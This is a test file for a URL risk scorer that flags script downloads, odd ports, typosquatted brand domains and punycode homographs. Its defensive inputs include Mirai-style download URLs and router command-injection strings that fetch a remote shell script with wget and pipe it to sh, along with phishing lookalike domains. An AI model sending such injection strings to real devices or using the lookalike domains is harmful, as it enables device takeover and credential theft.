import { describe, expect, it } from "vitest";

import { getUrlStructureRisk } from "@/lib/domain/url-structure-risk";

describe("getUrlStructureRisk", () => {
  it("detects script extensions and non-standard https port on literal IP", () => {
    const risk = getUrlStructureRisk("https://15.58.86.110:38376/bin.sh");
    expect(risk.reasons.join(" ")).toMatch(
      /script or shell.*non-standard HTTPS port \(38376\)/i,
    );
    expect(getUrlStructureRisk("http://example.com:8080/")).toEqual({
      scoreDelta: 0.12,
      reasons: [
        "The URL uses a non-standard HTTP port (8080), which is uncommon for typical web services.",
      ],
    });
  });

  it("scores an IPv6 literal on an odd port as it does an IPv4 one", () => {
    const ipv4 = getUrlStructureRisk("https://15.58.86.110:38376/");
    const ipv6 = getUrlStructureRisk("https://[2606:4700::1111]:38376/");
    expect(ipv4.scoreDelta).toBeCloseTo(0.26);
    expect(ipv6).toEqual(ipv4);
  });

  it("reads a host that ends in a dot as the same host", () => {
    // With the dot, the TLD of a brand's own ending read as a subdomain.
    for (const url of ["https://about.google/", "https://paypa1.com/"]) {
      expect(getUrlStructureRisk(url.replace(/\/$/, "./"))).toEqual(
        getUrlStructureRisk(url),
      );
    }
    expect(getUrlStructureRisk("https://about.google./").reasons).toEqual([]);
  });

  it("returns empty delta for a normal https URL", () => {
    const risk = getUrlStructureRisk("https://example.com/about");
    expect(risk.scoreDelta).toBe(0);
    expect(risk.reasons).toHaveLength(0);
  });

  it("does not treat ccTLDs in the hostname as script extensions", () => {
    for (const host of [
      "https://news.pl/",
      "https://example.py/",
      "https://nic.sh/",
    ]) {
      const risk = getUrlStructureRisk(host);
      expect(risk.reasons.join(" ")).not.toMatch(/script or shell/i);
      expect(risk.reasons.some((r) => r.includes(".pl"))).toBe(false);
    }
  });

  it.each([
    ["https://example.com/install.ps1", ".ps1"],
    ["http://45.33.20.10/bins/mirai.sh4", ".sh4"],
    ["https://example.com/cgi-bin/login.pl/session", ".pl"],
    ["https://example.com//a.sh?x=1", ".sh"],
    ["https://example.com/get?file=setup.py", ".py"],
    ["https://example.com/go?to=https%3A%2F%2Fcdn.example%2Frun.sh", ".sh"],
    // A command injected into a router's web page, encoded or not.
    ["http://45.33.20.10/shell?cd+/tmp;wget+http://9.9.9.9/jaws.sh;sh", ".sh"],
    ["http://45.33.20.10/x?c=wget%20http%3A%2F%2F9.9.9.9%2Fa.sh%7Csh", ".sh"],
  ])("flags the script file named in %s", (url, extension) => {
    const risk = getUrlStructureRisk(url);
    expect(risk.reasons).toContain(
      `The URL references script or shell content such as ${extension}.`,
    );
    expect(risk.scoreDelta).toBeGreaterThanOrEqual(0.18);
  });

  it.each([
    // Microsoft's sign-in link returning to SharePoint, and one level deeper.
    "https://login.microsoftonline.com/common/oauth2/authorize?redirect_uri=https%3A%2F%2Fcontoso.sharepoint.com%2F_forms%2Fdefault.aspx",
    "https://login.example.com/?state=u%3Dhttps%253A%252F%252Fallegro.pl%252Fkoszyk",
    "https://accounts.example.com/login?return=https://bun.sh/docs&hint=jan@onet.pl",
    "https://example.com/login?next=//allegro.pl/oferta",
    "https://example.com/login?next=https%3A%2F%2Fcandles.shop%2F",
    "https://example.com/index.shtml",
    "https://example.com/i18n/messages.pl.js",
  ])("does not read a site or a longer name as a script in %s", (url) => {
    expect(getUrlStructureRisk(url)).toEqual({ scoreDelta: 0, reasons: [] });
  });

  it("flags domains one typo away from an impersonated brand", () => {
    for (const url of [
      "https://paypa1.com/login",
      "https://payapl.com/",
      "https://microsofl.com/",
      "https://paypa1.co.uk/login",
      // One letter dropped, and one added.
      "https://gogle.com/",
      "https://paypall.com/",
      // Four letters, and still typos.
      "https://gmal.com/",
      "https://yaho.com/",
      "https://aple.com/",
    ]) {
      const risk = getUrlStructureRisk(url);
      expect(risk.reasons.join(" ")).toMatch(/one typo away/i);
      expect(risk.scoreDelta).toBeGreaterThanOrEqual(0.22);
    }
  });

  it("does not call an ordinary word a typo of a brand", () => {
    for (const url of [
      "https://mail.ru/",
      "https://mail.com/",
      "https://apply.com/",
      "https://cooking.com/",
      "https://stream.example/",
      "https://case.edu/",
    ]) {
      expect(getUrlStructureRisk(url), url).toEqual({
        scoreDelta: 0,
        reasons: [],
      });
    }
  });

  it("flags brand names attached with affixes or buried in subdomains", () => {
    const affix = getUrlStructureRisk("https://paypal-secure-login.example/");
    expect(affix.reasons.join(" ")).toMatch(/extra words to "paypal"/i);

    const subdomain = getUrlStructureRisk("https://paypal.com.evil.example/");
    expect(subdomain.reasons).toEqual([
      'The hostname puts "paypal" in front of a different domain (evil.example).',
    ]);
    // On a shared host, what the tenant put in front of its own name.
    const tenant = getUrlStructureRisk("https://paypal.com.foo.github.io/");
    expect(tenant.reasons).toEqual([
      'The hostname puts "paypal" in front of a different domain (foo.github.io).',
    ]);
  });

  it("does not hold a shared host's own name against its tenants", () => {
    for (const url of [
      "https://foo.github.io/",
      "https://foo.github.io/update/download",
      "https://www.foo.github.io/",
    ]) {
      expect(getUrlStructureRisk(url), url).toEqual({
        scoreDelta: 0,
        reasons: [],
      });
    }
  });

  it("never flags known official brand domains", () => {
    for (const url of [
      "https://www.paypal.com/",
      "https://paypal.co.uk/signin",
      "https://accounts.google.com/",
      "https://github.com/user/repo",
      "https://metamask.io/",
      "https://telegram.org/",
      "https://www.amazon.de/ap/signin",
      "https://www.amazon.com.au/",
      "https://www.google.de/",
      "https://www.google.co.jp/",
      "https://www.yahoo.co.jp/",
      "https://discord.gg/abc",
      "https://paypal.me/foo",
      "https://outlook.live.com/mail/",
      "https://outlook.office.com/mail/",
      "https://outlook.cloud.microsoft/mail/",
    ]) {
      const risk = getUrlStructureRisk(url);
      expect(risk.scoreDelta).toBe(0);
      expect(risk.reasons).toHaveLength(0);
    }
  });

  it("flags exact brand names on domains that aren't known to be the brand's", () => {
    for (const [url, domain, brand] of [
      ["https://google.support/account", "google.support", "google"],
      // A country ending alone proves nothing.
      ["https://paypal.de/", "paypal.de", "paypal"],
      ["https://amazon.xyz/", "amazon.xyz", "amazon"],
      ["https://paypal.github.io/login", "paypal.github.io", "paypal"],
      ["https://paypal.pages.dev/login", "paypal.pages.dev", "paypal"],
      [
        "https://paypal.claudeusercontent.com/login",
        "paypal.claudeusercontent.com",
        "paypal",
      ],
      [
        "https://paypal.tenant.cursorusercontent.com/login",
        "paypal.tenant.cursorusercontent.com",
        "paypal",
      ],
      [
        "https://paypal.tenant.aivencloud.com/login",
        "paypal.tenant.aivencloud.com",
        "paypal",
      ],
    ] as const) {
      const risk = getUrlStructureRisk(url);
      expect(risk.reasons).toEqual([
        `The domain (${domain}) uses the exact name "${brand}", but it isn't one of that brand's domains that we know.`,
      ]);
      expect(risk.scoreDelta).toBeGreaterThanOrEqual(0.22);
    }
  });

  it("does not false-positive on compound names without separators", () => {
    const risk = getUrlStructureRisk("https://amazonaws.com/bucket");
    expect(risk.reasons.join(" ")).not.toMatch(/typo|impersonation/i);
  });

  it("flags punycode hostnames mixing Latin with lookalike scripts", () => {
    // xn--pypal-4ve.com decodes to pаypal.com with a Cyrillic "а".
    const risk = getUrlStructureRisk("https://xn--pypal-4ve.com/");
    expect(risk.reasons.join(" ")).toMatch(/homograph/i);
    expect(risk.scoreDelta).toBeGreaterThanOrEqual(0.2);
  });

  it("leaves legitimate single-script internationalized domains alone", () => {
    // xn--80akhbyknj4f (испытание) is fully Cyrillic but not Latin-lookalike.
    const risk = getUrlStructureRisk("https://xn--80akhbyknj4f.com/");
    expect(risk.reasons.join(" ")).not.toMatch(/homograph/i);
  });
});
